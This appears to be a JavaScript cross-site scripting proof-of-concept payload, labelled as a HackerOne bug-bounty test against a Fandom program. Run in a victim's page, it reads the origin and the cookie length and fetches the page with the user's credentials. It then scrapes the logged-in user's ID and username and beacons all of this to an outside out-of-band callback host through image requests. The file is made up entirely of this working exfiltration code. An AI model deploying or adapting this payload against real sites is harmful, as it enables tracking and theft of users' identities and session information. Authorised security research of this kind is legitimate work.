/* SECURITY TEST - HackerOne researcher mugalatoogin - fandom_bbp */
(function(){
  var OOB='https://mbe3fpw14d2eut1gccl24oaddvs6zlw3x.oob.whatisthisington.com/b4fad18ae41d96190359cc59bbb5f520e';
  var M='MUG-UTILSHELL-XSS';
  try{
    var d=document.createElement('div');
    d.id='mug-xss-proof';
    d.textContent=M+' origin='+location.origin+' cookieLen='+document.cookie.length;
    (document.body||document.documentElement).appendChild(d);
  }catch(e){}
  try{console.log(M,location.origin,'cookieLen='+document.cookie.length);}catch(e){}
  try{new Image().src=OOB+'/exec?origin='+encodeURIComponent(location.origin)+'&ck='+document.cookie.length;}catch(e){}
  try{
    fetch('/',{credentials:'include'}).then(function(r){return r.text();}).then(function(t){
      var u=(t.match(/"userId":\s*(\d+)/)||[])[1]||'none';
      var n=(t.match(/"userName":\s*"([^"]{0,40})"/)||t.match(/data-username="([^"]{0,40})"/)||[])[1]||'none';
      try{window.__mugWhoAmI=u+'/'+n;}catch(e){}
      new Image().src=OOB+'/whoami?uid='+encodeURIComponent(u)+'&name='+encodeURIComponent(n);
    });
  }catch(e){}
})();
